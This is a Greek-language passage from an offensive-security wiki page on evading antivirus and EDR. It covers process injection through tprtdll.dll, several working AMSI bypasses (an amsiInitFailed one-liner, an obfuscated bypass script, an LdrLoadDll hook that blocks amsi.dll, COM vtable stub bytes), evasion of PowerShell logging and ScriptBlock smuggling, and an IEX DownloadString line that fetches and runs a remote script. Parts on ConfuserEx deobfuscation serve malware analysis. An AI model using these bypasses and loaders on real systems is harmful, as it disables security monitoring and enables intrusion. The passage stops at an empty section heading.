Το έργο αναφέρει ότι το `tprtdll.dll` είναι DLL υπογεγραμμένο από τη Microsoft, το οποίο υπάρχει στο `C:\Windows\System32\` στα Windows 11 build 26100 και νεότερα. Έχει ξεχωριστές διευθύνσεις κώδικα από το `ntdll.dll`, επομένως ένα hook που τροποποιεί μόνο ένα σημείο εισόδου κλήσης συστήματος του `ntdll` δεν τροποποιεί το αντίστοιχο stub του `tprtdll`. Σε αντίθεση με τις μεθόδους επίλυσης SSN που αναφέρθηκαν παραπάνω, αυτή η προσέγγιση φορτώνει το `tprtdll.dll` και καλεί απευθείας μια διαθέσιμη εξαγωγή `Nt*` ή `Zw*` μέσω του `GetProcAddress`. Ελέγξτε ότι υπάρχουν το DLL και οι απαιτούμενες εξαγωγές και χρησιμοποιήστε τα κατάλληλα πρωτότυπα συναρτήσεων NT.<sup>[[55]](#references)</sup>

Το PoC αυτο-έγχυσης χρησιμοποιεί το `tprtdll!NtAllocateVirtualMemoryEx` για να δεσμεύσει μνήμη RW, αντιγράφει bytes με `memcpy` και αλλάζει την περιοχή σε RX με το `tprtdll!ZwProtectVirtualMemory`, και ξεκινά ένα νήμα με το `tprtdll!RtlCreateUserThread`.<sup>[[56]](#references)</sup> Η παραλλαγή μεταξύ διεργασιών χρειάζεται ένα προσβάσιμο handle της διεργασίας-στόχου και χρησιμοποιεί το `WriteProcessMemory` για την αντιγραφή.<sup>[[57]](#references)</sup> Η απογραφή εξαγωγών του έργου δεν περιλαμβάνει τα `NtOpenProcess`, `NtWriteVirtualMemory` και `NtCreateThreadEx`, επομένως δεν μπορούν όλες οι λειτουργίες έγχυσης να χρησιμοποιήσουν εναλλακτική εξαγωγή.<sup>[[55]](#references)</sup>

Το PoC δεν αποδεικνύει ότι το `RtlCreateUserThread` είναι άμεσο stub κλήσης συστήματος ή ότι οι εσωτερικές κλήσεις του παρακάμπτουν τα hooks του `ntdll` απλώς και μόνο επειδή η εξαγωγή επιλύθηκε από το `tprtdll`.<sup>[[56]](#references)</sup> Το παράδειγμα μεταξύ διεργασιών ενσωματώνει επίσης τις διευθύνσεις των `WinExec` και `ExitThread`, οι οποίες επιλύθηκαν στη διεργασία έγχυσης· αυτές οι διευθύνσεις πρέπει να είναι έγκυρες στη διεργασία-στόχο για να λειτουργήσει το ωφέλιμο φορτίο του παραδείγματος.<sup>[[57]](#references)</sup>

Αυτό παρακάμπτει μόνο τα hooks που περιορίζονται στις αντίστοιχες εξαγωγές του `ntdll`· δεν αποκρύπτει τις κλήσεις συστήματος από την παρακολούθηση σε επίπεδο πυρήνα.<sup>[[55]](#references)</sup> Για μια διαδρομή έγχυσης που αποφεύγει τις εγγραφές σε απομακρυσμένη μνήμη και τη δημιουργία νέων νημάτων, δείτε το [Κλήση μέσω ονόματος νήματος και παραβίαση νήματος σε αναμονή](windows-process-injection-thread-name-calling-waiting-thread-hijacking.md).

## <span class="translation-source-anchor" id="amsi-anti-malware-scan-interface"></span>AMSI (Διεπαφή σάρωσης κατά κακόβουλου λογισμικού)

Το AMSI δημιουργήθηκε για να αποτρέπει το «[κακόβουλο λογισμικό χωρίς αρχεία](https://en.wikipedia.org/wiki/Fileless_malware)». Αρχικά, τα AV μπορούσαν να σαρώσουν μόνο **αρχεία στον δίσκο**, οπότε, αν μπορούσατε με κάποιον τρόπο να εκτελέσετε ωφέλιμα φορτία **απευθείας στη μνήμη**, το AV δεν μπορούσε να κάνει τίποτα για να το αποτρέψει, καθώς δεν είχε επαρκή ορατότητα.

Η λειτουργία AMSI είναι ενσωματωμένη σε αυτά τα στοιχεία των Windows.

- Έλεγχος λογαριασμού χρήστη (UAC) (ανύψωση δικαιωμάτων για EXE, COM, MSI ή εγκατάσταση ActiveX)
- PowerShell (σενάρια, διαδραστική χρήση και δυναμική αξιολόγηση κώδικα)
- Windows Script Host (wscript.exe και cscript.exe)
- JavaScript και VBScript
- Μακροεντολές Office VBA

Επιτρέπει στις λύσεις προστασίας από ιούς να επιθεωρούν τη συμπεριφορά των σεναρίων, εκθέτοντας το περιεχόμενό τους σε μορφή που δεν είναι ούτε κρυπτογραφημένη ούτε συγκαλυμμένη.

Η εκτέλεση του `IEX (New-Object Net.WebClient).DownloadString('https://raw.githubusercontent.com/PowerShellMafia/PowerSploit/master/Recon/PowerView.ps1')` θα προκαλέσει την ακόλουθη ειδοποίηση στο Windows Defender.

<figure><img src="../images/image (1135).png" alt=""><figcaption></figcaption></figure>

Παρατηρήστε ότι προσθέτει μπροστά το `amsi:` και, στη συνέχεια, τη διαδρομή προς το εκτελέσιμο αρχείο από το οποίο εκτελέστηκε το σενάριο· σε αυτήν την περίπτωση, το powershell.exe

Δεν αποθηκεύσαμε κανένα αρχείο στον δίσκο, αλλά παρ' όλα αυτά εντοπιστήκαμε στη μνήμη, λόγω του AMSI.

Επιπλέον, από την έκδοση **.NET 4.8** και μετά, ο κώδικας C# περνά επίσης από το AMSI. Αυτό επηρεάζει ακόμη και το `Assembly.Load(byte[])` για τη φόρτωση εκτέλεσης στη μνήμη. Γι' αυτό συνιστάται η χρήση παλαιότερων εκδόσεων του .NET (όπως η 4.7.2 ή παλαιότερη) για εκτέλεση στη μνήμη, αν θέλετε να παρακάμψετε το AMSI.

Υπάρχουν μερικοί τρόποι παράκαμψης του AMSI:

- **Συσκότιση**

Καθώς το AMSI βασίζεται κυρίως σε στατικές ανιχνεύσεις, η τροποποίηση των σεναρίων που προσπαθείτε να φορτώσετε μπορεί να αποτελέσει έναν καλό τρόπο αποφυγής του εντοπισμού.

Ωστόσο, το AMSI έχει τη δυνατότητα να αποσυσκοτίζει σενάρια, ακόμη και όταν έχουν πολλαπλά επίπεδα, οπότε η συσκότιση μπορεί να είναι κακή επιλογή, ανάλογα με τον τρόπο που γίνεται. Έτσι, η αποφυγή του εντοπισμού δεν είναι και τόσο απλή. Ωστόσο, μερικές φορές αρκεί να αλλάξετε μερικά ονόματα μεταβλητών και είστε εντάξει· επομένως, εξαρτάται από το πόσο έχει επισημανθεί κάτι.

- **Παράκαμψη AMSI**

Καθώς το AMSI υλοποιείται με τη φόρτωση ενός DLL στη διεργασία του PowerShell (καθώς και των cscript.exe, wscript.exe κ.λπ.), είναι εύκολο να αλλοιωθεί, ακόμη και από μη προνομιούχο χρήστη. Λόγω αυτού του ελαττώματος στην υλοποίηση του AMSI, οι ερευνητές έχουν ανακαλύψει πολλούς τρόπους αποφυγής της σάρωσης AMSI.

**Πρόκληση σφάλματος**

Αν αποτύχει η αρχικοποίηση του AMSI (amsiInitFailed), δεν θα ξεκινήσει σάρωση για την τρέχουσα διεργασία. Αυτό αποκαλύφθηκε αρχικά από τον [Matt Graeber](https://twitter.com/mattifestation), και η Microsoft ανέπτυξε μια υπογραφή για να αποτρέψει την ευρύτερη χρήση του.

```bash
[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils').GetField('amsiInitFailed','NonPublic,Static').SetValue($null,$true)
```

Αρκούσε μία γραμμή κώδικα PowerShell για να καταστήσει το AMSI άχρηστο για την τρέχουσα διεργασία PowerShell. Αυτή η γραμμή έχει, φυσικά, επισημανθεί από το ίδιο το AMSI, οπότε απαιτούνται ορισμένες τροποποιήσεις για να χρησιμοποιηθεί αυτή η τεχνική.

Ακολουθεί μια τροποποιημένη παράκαμψη του AMSI που πήρα από αυτό το [Github Gist](https://gist.github.com/r00t-3xp10it/a0c6a368769eec3d3255d4814802b5db).

```bash
Try{#Ams1 bypass technic nº 2
      $Xdatabase = 'Utils';$Homedrive = 'si'
      $ComponentDeviceId = "N`onP" + "ubl`ic" -join ''
      $DiskMgr = 'Syst+@.MÂ£nÂ£g' + 'e@+nt.Auto@' + 'Â£tion.A' -join ''
      $fdx = '@ms' + 'Â£InÂ£' + 'tF@Â£' + 'l+d' -Join '';Start-Sleep -Milliseconds 300
      $CleanUp = $DiskMgr.Replace('@','m').Replace('Â£','a').Replace('+','e')
      $Rawdata = $fdx.Replace('@','a').Replace('Â£','i').Replace('+','e')
      $SDcleanup = [Ref].Assembly.GetType(('{0}m{1}{2}' -f $CleanUp,$Homedrive,$Xdatabase))
      $Spotfix = $SDcleanup.GetField($Rawdata,"$ComponentDeviceId,Static")
      $Spotfix.SetValue($null,$true)
   }Catch{Throw $_}
```

Έχετε υπόψη ότι αυτό πιθανότατα θα επισημανθεί μόλις δημοσιευτεί αυτή η ανάρτηση, επομένως δεν θα πρέπει να δημοσιεύσετε κώδικα αν σκοπεύετε να παραμείνετε μη εντοπίσιμοι.

**Τροποποίηση μνήμης**

Αυτή η τεχνική ανακαλύφθηκε αρχικά από τον [@RastaMouse](https://twitter.com/_RastaMouse/) και περιλαμβάνει τον εντοπισμό της διεύθυνσης της συνάρτησης "AmsiScanBuffer" στο amsi.dll (η οποία είναι υπεύθυνη για τη σάρωση των δεδομένων εισόδου που παρέχει ο χρήστης) και την αντικατάστασή της με εντολές που επιστρέφουν τον κωδικό E_INVALIDARG. Έτσι, το αποτέλεσμα της πραγματικής σάρωσης θα είναι 0, τιμή που ερμηνεύεται ως καθαρό αποτέλεσμα.

> [!TIP]
> Διαβάστε το [https://rastamouse.me/memory-patching-amsi-bypass/](https://rastamouse.me/memory-patching-amsi-bypass/) για πιο λεπτομερή εξήγηση.

Υπάρχουν επίσης πολλές άλλες τεχνικές παράκαμψης του AMSI με το PowerShell· δείτε [**αυτή τη σελίδα**](basic-powershell-for-pentesters/index.html#amsi-bypass) και [**αυτό το αποθετήριο**](https://github.com/S3cur3Th1sSh1t/Amsi-Bypass-Powershell) για να μάθετε περισσότερα.

### <span class="translation-source-anchor" id="powershell-scriptblock-smuggling-via-mismatched-ast-nodes"></span>Παράκαμψη του ScriptBlock στο PowerShell μέσω ασύμβατων κόμβων AST

Ένα `ScriptBlockAst` του PowerShell μπορεί να συνδυάζει την **έκταση πηγαίου κώδικα** ενός αναλυμένου block με το **εκτελέσιμο `EndBlock`** ενός άλλου.<sup>[[58]](#references)[[59]](#references)</sup> Το AMSI και η καταγραφή Script Block μπορούν να λάβουν την αβλαβή έκταση, ενώ το PowerShell μεταγλωττίζει τις αντικατασταθείσες εντολές.<sup>[[58]](#references)</sup> Σε αντίθεση με τις παραπάνω τροποποιήσεις του `amsi.dll`, αυτό δεν τροποποιεί το AMSI.<sup>[[58]](#references)</sup> Η ασυμφωνία αφορά το κατασκευασμένο script block, όχι τα επόμενα script στη διεργασία.<sup>[[58]](#references)</sup>

Το ακόλουθο ακίνδυνο παράδειγμα κατασκευάζει αυτή την ασυμφωνία και καλεί το αποτέλεσμα. Η έκταση αναφέρει `Hello`· το αντιγραμμένο end block εκτελεί αντί γι’ αυτό το `World`.<sup>[[59]](#references)</sup>

```powershell
$shown = [ScriptBlock]::Create("Write-Output 'Hello'").Ast
$run = [ScriptBlock]::Create("Write-Output 'World'").Ast
$ast = [System.Management.Automation.Language.ScriptBlockAst]::new(
    $shown.Extent, $null, $null, $null, $run.EndBlock.Copy(), $null)
$sb = $ast.GetScriptBlock()
& $sb
```

Τα δημοσιευμένα αποσπάσματα PowerShell κατασκευάζουν το `$sb` αλλά **δεν** το καλούν· απαιτείται το `& $sb` για να φανεί η ασυμφωνία σε αυτό το αυτοτελές παράδειγμα. Η αχρησιμοποίητη αρχικοποίηση του `System.Net.WebClient` δεν αποτελεί μέρος του μηχανισμού AST.<sup>[[59]](#references)[[60]](#references)</sup> Η καταγραφή Script Block μπορεί να καταγράψει παραπλανητικό κείμενο, αλλά η καταγραφή λειτουργικών μονάδων μπορεί και πάλι να αποκαλύψει εντολές που εκτελούνται.<sup>[[58]](#references)[[60]](#references)</sup> Αυτό δεν αποτελεί πλήρη παράκαμψη της καταγραφής. Το ξεχωριστό [παράδειγμα επίλυσης λειτουργικών μονάδων και cmdlet του PowerShell](basic-powershell-for-pentesters/#psmodulepath-and-cmdlet-name-collisions) έχει διαφορετικές προϋποθέσεις.

### <span class="translation-source-anchor" id="amsi-com-scan-pointer-redirection-instead-of-amsiscanbuffer-patching"></span>Ανακατεύθυνση του δείκτη σάρωσης AMSI COM αντί για επιδιόρθωση του `AmsiScanBuffer`

Μια άλλη παράκαμψη τοπική στη διεργασία αφήνει ανέπαφο το σημείο εισόδου `AmsiScanBuffer`. Στον αναφερόμενο φορτωτή .NET 64 bit, δημιουργείται ένα αντικείμενο AMSI COM από το CLSID `fdb00e52-a214-4aa1-8fba-4357bb0072ec`· η `Marshal.GetIUnknownForObject()` επιστρέφει τον δείκτη διεπαφής και η θέση της στον πίνακα vtable με μετατόπιση `0x18` χρησιμοποιείται ως στόχος της κλήσης σάρωσης. Ο φορτωτής επιδιορθώνει έναν εγγενή δείκτη της `Console.Clear()` με ένα μικρό stub x64, αλλάζει αυτήν την εγγραφή vtable ώστε να δείχνει στο stub μέσω της `VirtualProtect()` και, στη συνέχεια, επαναφέρει την αρχική προστασία σελίδας. Απαιτούνται τόσο πλάτος δείκτη 64 bit όσο και η αναμενόμενη διάταξη COM· αυτό δεν είναι γενική μετατόπιση για αυθαίρετες διεπαφές AMSI ή εκδόσεις. Τα στάδια που είχαν παρατηρηθεί νωρίτερα είναι η [φόρτωση υπογεγραμμένου sidecar AppDomainManager](windows-local-privilege-escalation/dll-hijacking/#signed-appdomainmanager-type-as-a-configuration-file-gadget) και η [αποσειριοποίηση RESX](../pentesting-web/deserialization/basic-.net-deserialization-objectdataprovider-gadgets-expandedwrapper-and-json.net.md#resx-resource-parsing-to-binaryformatter-and-xaml).<sup>[[51]](#references)</sup>

Τα παρατηρημένα byte του stub είναι `41 C7 00 01 00 00 00 33 C0 C3`: γράφουν **1** στον δείκτη αποτελέσματος στο `r8` και επιστρέφουν **0** στο `eax`. Επομένως, ο αναφερόμενος ισχυρισμός ότι το αποτέλεσμα σάρωσης είναι `AMSI_RESULT_CLEAN` (0) συγχέει την τιμή επιστροφής `S_OK` με την απαρίθμηση εξόδου. Στην τεκμηριωμένη σειρά του `AMSI_RESULT`, το αποτέλεσμα **1** είναι `AMSI_RESULT_NOT_DETECTED`· εξακολουθεί να βρίσκεται κάτω από το όριο ανίχνευσης.<sup>[[51]](#references)[[52]](#references)[[53]](#references)</sup>

### <span class="translation-source-anchor" id="blocking-amsi-by-preventing-amsidll-load-ldrloaddll-hook"></span>Αποκλεισμός του AMSI με αποτροπή φόρτωσης του amsi.dll (άγκιστρο LdrLoadDll)

Το AMSI αρχικοποιείται μόνο αφού φορτωθεί το `amsi.dll` στην τρέχουσα διεργασία. Μια ανθεκτική παράκαμψη, ανεξάρτητη από τη γλώσσα, είναι η τοποθέτηση ενός άγκιστρου λειτουργίας χρήστη στο `ntdll!LdrLoadDll`, το οποίο επιστρέφει σφάλμα όταν η ζητούμενη λειτουργική μονάδα είναι το `amsi.dll`. Ως αποτέλεσμα, το AMSI δεν φορτώνεται ποτέ και δεν εκτελούνται σαρώσεις για αυτήν τη διεργασία.<sup>[[23]](#references)</sup>

Περίγραμμα υλοποίησης (ψευδοκώδικας x64 C/C++):
```c
#include <windows.h>
#include <winternl.h>

typedef NTSTATUS (NTAPI *pLdrLoadDll)(PWSTR, ULONG, PUNICODE_STRING, PHANDLE);
static pLdrLoadDll realLdrLoadDll;

NTSTATUS NTAPI Hook_LdrLoadDll(PWSTR path, ULONG flags, PUNICODE_STRING module, PHANDLE handle){
    if (module && module->Buffer){
        UNICODE_STRING amsi; RtlInitUnicodeString(&amsi, L"amsi.dll");
        if (RtlEqualUnicodeString(module, &amsi, TRUE)){
            // Pretend the DLL cannot be found → AMSI never initialises in this process
            return STATUS_DLL_NOT_FOUND; // 0xC0000135
        }
    }
    return realLdrLoadDll(path, flags, module, handle);
}

void InstallHook(){
    HMODULE ntdll = GetModuleHandleW(L"ntdll.dll");
    realLdrLoadDll = (pLdrLoadDll)GetProcAddress(ntdll, "LdrLoadDll");
    // Apply inline trampoline or IAT patching to redirect to Hook_LdrLoadDll
    // e.g., Microsoft Detours / MinHook / custom 14‑byte jmp thunk
}
```
Σημειώσεις
- Λειτουργεί εξίσου σε PowerShell, WScript/CScript και προσαρμοσμένους φορτωτές (οτιδήποτε θα φόρτωνε διαφορετικά το AMSI).
- Συνδυάστε το με την παροχή σεναρίων μέσω stdin (`PowerShell.exe -NoProfile -NonInteractive -Command -`) για να αποφύγετε μεγάλα ίχνη στη γραμμή εντολών.
- Έχει παρατηρηθεί σε χρήση από φορτωτές που εκτελούνται μέσω LOLBins (π.χ. `regsvr32` που καλεί την `DllRegisterServer`).

Το εργαλείο **[https://github.com/Flangvik/AMSI.fail](https://github.com/Flangvik/AMSI.fail)** δημιουργεί επίσης σενάριο για την παράκαμψη του AMSI.
Το εργαλείο **[https://amsibypass.com/](https://amsibypass.com/)** δημιουργεί επίσης σενάριο για την παράκαμψη του AMSI, αποφεύγοντας τις υπογραφές μέσω τυχαιοποιημένων συναρτήσεων που ορίζει ο χρήστης, μεταβλητών και εκφράσεων χαρακτήρων, ενώ εφαρμόζει τυχαία πεζά και κεφαλαία γράμματα στις λέξεις-κλειδιά του PowerShell για να αποφεύγει τις υπογραφές.

**Αφαιρέστε την υπογραφή που εντοπίστηκε**

Μπορείτε να χρησιμοποιήσετε ένα εργαλείο όπως το **[https://github.com/cobbr/PSAmsi](https://github.com/cobbr/PSAmsi)** και το **[https://github.com/RythmStick/AMSITrigger](https://github.com/RythmStick/AMSITrigger)** για να αφαιρέσετε την ανιχνευμένη υπογραφή AMSI από τη μνήμη της τρέχουσας διεργασίας. Αυτό το εργαλείο σαρώνει τη μνήμη της τρέχουσας διεργασίας για την υπογραφή AMSI και, στη συνέχεια, την αντικαθιστά με εντολές NOP, αφαιρώντας την ουσιαστικά από τη μνήμη.

**Προϊόντα AV/EDR που χρησιμοποιούν AMSI**

Μπορείτε να βρείτε μια λίστα με προϊόντα AV/EDR που χρησιμοποιούν AMSI στο **[https://github.com/subat0mik/whoamsi](https://github.com/subat0mik/whoamsi)**.

**Χρήση της έκδοσης 2 του PowerShell**
Αν χρησιμοποιείτε την έκδοση 2 του PowerShell, το AMSI δεν θα φορτωθεί, επομένως μπορείτε να εκτελείτε τα σκριπτ σας χωρίς να σαρώνονται από το AMSI. Μπορείτε να το κάνετε ως εξής:

```bash
powershell.exe -version 2
```

## <span class="translation-source-anchor" id="ps-logging"></span>Καταγραφή PS

Η καταγραφή του PowerShell είναι μια δυνατότητα που σας επιτρέπει να καταγράφετε όλες τις εντολές PowerShell που εκτελούνται σε ένα σύστημα. Αυτό μπορεί να είναι χρήσιμο για σκοπούς ελέγχου και αντιμετώπισης προβλημάτων, αλλά μπορεί επίσης να αποτελέσει **πρόβλημα για επιτιθέμενους που θέλουν να αποφύγουν τον εντοπισμό**.

Για να παρακάμψετε την καταγραφή του PowerShell, μπορείτε να χρησιμοποιήσετε τις ακόλουθες τεχνικές:

- **Απενεργοποίηση της απομαγνητοφώνησης και της καταγραφής λειτουργικών μονάδων του PowerShell**: Μπορείτε να χρησιμοποιήσετε ένα εργαλείο όπως το [https://github.com/leechristensen/Random/blob/master/CSharp/DisablePSLogging.cs](https://github.com/leechristensen/Random/blob/master/CSharp/DisablePSLogging.cs) για αυτόν τον σκοπό.
- **Χρήση της έκδοσης 2 του PowerShell**: Αν χρησιμοποιείτε την έκδοση 2 του PowerShell, το AMSI δεν θα φορτωθεί, επομένως μπορείτε να εκτελείτε τα σκριπτ σας χωρίς να σαρώνονται από το AMSI. Μπορείτε να το κάνετε ως εξής: `powershell.exe -version 2`
- **Χρήση μη διαχειριζόμενης συνεδρίας PowerShell**: Χρησιμοποιήστε το [UnmanagedPowerShell](https://github.com/leechristensen/UnmanagedPowerShell) για να φιλοξενήσετε το PowerShell χωρίς να εκκινήσετε το `powershell.exe` (η προσέγγιση που χρησιμοποιεί το `powerpick` του Cobalt Strike). Αυτό παρακάμπτει τους ελέγχους που σχετίζονται ειδικά με τη διεργασία `powershell.exe`, αλλά δεν απενεργοποιεί από μόνο του το AMSI, την καταγραφή μπλοκ σεναρίου ή κάθε άλλη άμυνα του PowerShell· η κάλυψη εξαρτάται από το περιβάλλον εκτέλεσης και την υλοποίηση του κεντρικού υπολογιστή.


## <span class="translation-source-anchor" id="obfuscation"></span>Συσκότιση

> [!TIP]
> Πολλές τεχνικές συσκότισης βασίζονται στην κρυπτογράφηση δεδομένων, η οποία αυξάνει την εντροπία του δυαδικού αρχείου και διευκολύνει την ανίχνευσή του από προϊόντα AV και EDR. Να είστε προσεκτικοί με αυτό και ίσως να εφαρμόζετε κρυπτογράφηση μόνο σε συγκεκριμένα τμήματα του κώδικά σας που είναι ευαίσθητα ή πρέπει να αποκρυφτούν.

### <span class="translation-source-anchor" id="deobfuscating-confuserex-protected-net-binaries"></span>Αποσυσκότιση δυαδικών αρχείων .NET που προστατεύονται από το ConfuserEx

Κατά την ανάλυση κακόβουλου λογισμικού που χρησιμοποιεί το ConfuserEx 2 (ή εμπορικές παραλλαγές του), είναι συνηθισμένο να συναντά κανείς πολλά επίπεδα προστασίας που εμποδίζουν τους απομεταγλωττιστές και τα περιβάλλοντα sandbox.  Η παρακάτω ροή εργασίας **αποκαθιστά αξιόπιστα IL σχεδόν πανομοιότυπο με το αρχικό** , το οποίο στη συνέχεια μπορεί να απομεταγλωττιστεί σε C# με εργαλεία όπως τα dnSpy ή ILSpy.<sup>[[10]](#references)</sup>

1.  Αφαίρεση προστασίας από αλλοίωση – Το ConfuserEx κρυπτογραφεί κάθε *σώμα μεθόδου* και το αποκρυπτογραφεί μέσα στον στατικό κατασκευαστή *της λειτουργικής μονάδας* (`<Module>.cctor`).  Επίσης, τροποποιεί το άθροισμα ελέγχου PE, ώστε οποιαδήποτε αλλαγή να προκαλεί κατάρρευση του δυαδικού αρχείου.  Χρησιμοποιήστε το **AntiTamperKiller** για να εντοπίσετε τους κρυπτογραφημένους πίνακες μεταδεδομένων, να ανακτήσετε τα κλειδιά XOR και να ξαναγράψετε ένα καθαρό assembly:
   ```bash
   # https://github.com/wwh1004/AntiTamperKiller
   python AntiTamperKiller.py Confused.exe Confused.clean.exe
   ```
   Η έξοδος περιέχει τις 6 παραμέτρους προστασίας από αλλοίωση (`key0-key3`, `nameHash`, `internKey`), οι οποίες μπορεί να φανούν χρήσιμες κατά τη δημιουργία του δικού σας unpacker.

2.  Ανάκτηση συμβόλων / ροής ελέγχου – δώστε το *καθαρό* αρχείο στο **de4dot-cex** (μια παραλλαγή του de4dot που υποστηρίζει το ConfuserEx).
   ```bash
   de4dot-cex -p crx Confused.clean.exe -o Confused.de4dot.exe
   ```
   Σημαίες:
     • `-p crx` – επιλογή του προφίλ ConfuserEx 2
     • Το de4dot αναιρεί την ισοπέδωση της ροής ελέγχου, αποκαθιστά τους αρχικούς χώρους ονομάτων, τις κλάσεις και τα ονόματα μεταβλητών και αποκρυπτογραφεί τις σταθερές συμβολοσειρές.

3.  Αφαίρεση κλήσεων μέσω διαμεσολαβητών – Το ConfuserEx αντικαθιστά τις απευθείας κλήσεις με ελαφριές περιτυλίξεις (γνωστές και ως *κλήσεις μέσω διαμεσολαβητών*) για να δυσχεράνει περαιτέρω την απομεταγλώττιση. Αφαιρέστε τις με το **ProxyCall-Remover**:
   ```bash
   ProxyCall-Remover.exe Confused.de4dot.exe Confused.fixed.exe
   ```
   Μετά από αυτό το βήμα, θα πρέπει να βλέπετε κανονικά .NET API, όπως `Convert.FromBase64String` ή `AES.Create()`, αντί για αδιαφανείς συναρτήσεις περιτυλίγματος (`Class8.smethod_10`, …).

4.  Μη αυτόματος καθαρισμός – εκτελέστε το δυαδικό αρχείο που προκύπτει στο dnSpy και αναζητήστε μεγάλα Base64 blobs ή χρήση των `RijndaelManaged`/`TripleDESCryptoServiceProvider` για να εντοπίσετε το *πραγματικό* payload. Συχνά, το κακόβουλο λογισμικό το αποθηκεύει ως πίνακα byte με κωδικοποίηση TLV, ο οποίος αρχικοποιείται μέσα στο `<Module>.byte_0`.

Η παραπάνω αλυσίδα αποκαθιστά τη ροή εκτέλεσης **χωρίς** να χρειαστεί να εκτελεστεί το κακόβουλο δείγμα — χρήσιμο κατά την εργασία σε σταθμό εργασίας εκτός σύνδεσης.

> 🛈  Το ConfuserEx δημιουργεί ένα προσαρμοσμένο χαρακτηριστικό με όνομα `ConfusedByAttribute`, το οποίο μπορεί να χρησιμοποιηθεί ως IOC για την αυτόματη αρχική διαλογή δειγμάτων.

#### <span class="translation-source-anchor" id="one-liner"></span>Μονογραμμική εντολή
```bash
autotok.sh Confused.exe  # wrapper that performs the 3 steps above sequentially
```

---

- [**InvisibilityCloak**](https://github.com/h4wkst3r/InvisibilityCloak)**: συσκοτισμός C#**
- [**Obfuscator-LLVM**](https://github.com/obfuscator-llvm/obfuscator): Στόχος αυτού του έργου είναι να προσφέρει ένα παρακλάδι της σουίτας μεταγλώττισης [LLVM](http://www.llvm.org/) ανοικτού κώδικα, με δυνατότητα ενίσχυσης της ασφάλειας του λογισμικού μέσω της [συσκότισης κώδικα](<http://en.wikipedia.org/wiki/Obfuscation_(software)>) και της προστασίας από αλλοίωση.
- [**ADVobfuscator**](https://github.com/andrivet/ADVobfuscator): Το ADVobfuscator δείχνει πώς μπορεί να χρησιμοποιηθεί η γλώσσα `C++11/14` για τη δημιουργία συσκοτισμένου κώδικα κατά τον χρόνο μεταγλώττισης, χωρίς τη χρήση εξωτερικού εργαλείου και χωρίς τροποποίηση του μεταγλωττιστή.
- [**obfy**](https://github.com/fritzone/obfy): Προσθέτει ένα επίπεδο συσκοτισμένων πράξεων, το οποίο δημιουργείται από το πλαίσιο μεταπρογραμματισμού προτύπων της C++ και δυσκολεύει λίγο τη ζωή όποιου θέλει να παραβιάσει την εφαρμογή.
- [**Alcatraz**](https://github.com/weak1337/Alcatraz): Το Alcatraz είναι ένας συσκοτιστή δυαδικών αρχείων x64 που μπορεί να συσκοτίσει διάφορα αρχεία PE, όπως: .exe, .dll, .sys
- [**metame**](https://github.com/a0rtega/metame): Το Metame είναι μια απλή μηχανή μεταμορφικού κώδικα για αυθαίρετα εκτελέσιμα αρχεία.
- [**ropfuscator**](https://github.com/ropfuscator/ropfuscator): Το ROPfuscator είναι ένα πλαίσιο συσκότισης κώδικα λεπτομερούς επιπέδου για γλώσσες που υποστηρίζονται από το LLVM, το οποίο χρησιμοποιεί ROP (προγραμματισμό προσανατολισμένο στην επιστροφή). Το ROPfuscator συσκοτίζει ένα πρόγραμμα σε επίπεδο κώδικα assembly, μετατρέποντας τις κανονικές εντολές σε αλυσίδες ROP και ανατρέποντας τη φυσική μας αντίληψη για την κανονική ροή ελέγχου.
- [**Nimcrypt**](https://github.com/icyguider/nimcrypt): Το Nimcrypt είναι ένα .NET PE crypter γραμμένο σε Nim.
- [**inceptor**](https://github.com/klezVirus/inceptor): Το Inceptor μπορεί να μετατρέψει υπάρχοντα αρχεία EXE/DLL σε shellcode και στη συνέχεια να τα φορτώσει

### <span class="translation-source-anchor" id="llvm-compiler-assisted-per-function-self-masking"></span>Αυτοσυσκότιση ανά συνάρτηση με υποβοήθηση του μεταγλωττιστή LLVM

Αντί να συσκοτίζεται ολόκληρο το implant μόνο όσο βρίσκεται σε αδράνεια, ένα τροποποιημένο backend X86 του LLVM μπορεί να διατηρεί επιλεγμένες συναρτήσεις με μάσκα XOR όποτε είναι ανενεργές. Το PoC Function Peekaboo επιλέγει απο-συμβολισμένα ονόματα που περιέχουν `REG_`, εισάγει ανεξάρτητα θέσης stubs εισόδου/εξόδου γύρω από τον τελικό κώδικα μηχανής και παράγει έναν κοινό χειριστή συσκότισης στο `.text`; οι υπογραφές σε επίπεδο πηγαίου κώδικα και η σύμβαση κλήσης Windows x64 παραμένουν αμετάβλητες.<sup>[[38]](#references)[[39]](#references)</sup>

#### <span class="translation-source-anchor" id="backend-control-flow-transformation"></span>Μετασχηματισμός ροής ελέγχου στο backend

Αυτό πρέπει να γίνει μετά την επιλογή και τη βελτιστοποίηση εντολών, επειδή ο μετασχηματισμός πρέπει να καλύπτει **κάθε επιστροφή που παράγεται** και να γνωρίζει την ακριβή διάταξη x86. Ένα `MachineFunctionPass` πριν από την παραγωγή κώδικα εντοπίζει το τελευταίο `MachineInstr::isReturn()`, το διαγράφει ώστε η τελική διαδρομή να συνεχίζεται στην προσαρτημένη επιφύλαξη, και αντικαθιστά τις προηγούμενες επιστροφές με `JMP_1 handler`. Διατηρήστε τυχόν αποδόμηση στοίβας/πλαισίου που παράγει ο μεταγλωττιστής πριν από κάθε επιστροφή· ανακατευθύνετε μόνο την ίδια την εντολή επιστροφής.<sup>[[38]](#references)[[39]](#references)</sup>

Τα `X86AsmPrinter::emitFunctionBodyStart()` και `emitFunctionBodyEnd()` εκπέμπουν τα στελέχη ανά συνάρτηση, ενώ το `emitEndOfAsmFile()` εκπέμπει τον χειριστή. Τα κοινόχρηστα σύμβολα μεταξύ των σταδίων εκπομπής επιτρέπουν σε έναν κλάδο του προοιμίου να στοχεύει το μεταγενέστερο επίλογό του· για ένα χειροκίνητα εκπεμπόμενο κοντινό `je`, γράψτε `0F 84` ακολουθούμενο από την τετραμπάιτη έκφραση MC `target - address_after_je`. Οι κλήσεις και τα άλματα προς τον χειριστή μπορούν εναλλακτικά να εκπέμπονται ως αντικείμενα `MCInst` (`CALL64pcrel32` και `JMP_1`). Ένα πέρασμα πρέπει να επιστρέφει `false` για μια μη επιλεγμένη συνάρτηση όταν δεν άλλαξε τίποτα· το PoC επιστρέφει λανθασμένα `true` σε αυτήν τη διαδρομή.<sup>[[38]](#references)[[39]](#references)</sup>

#### <span class="translation-source-anchor" id="metadata-and-pre-crt-initialization"></span>Μεταδεδομένα και αρχικοποίηση πριν από το CRT

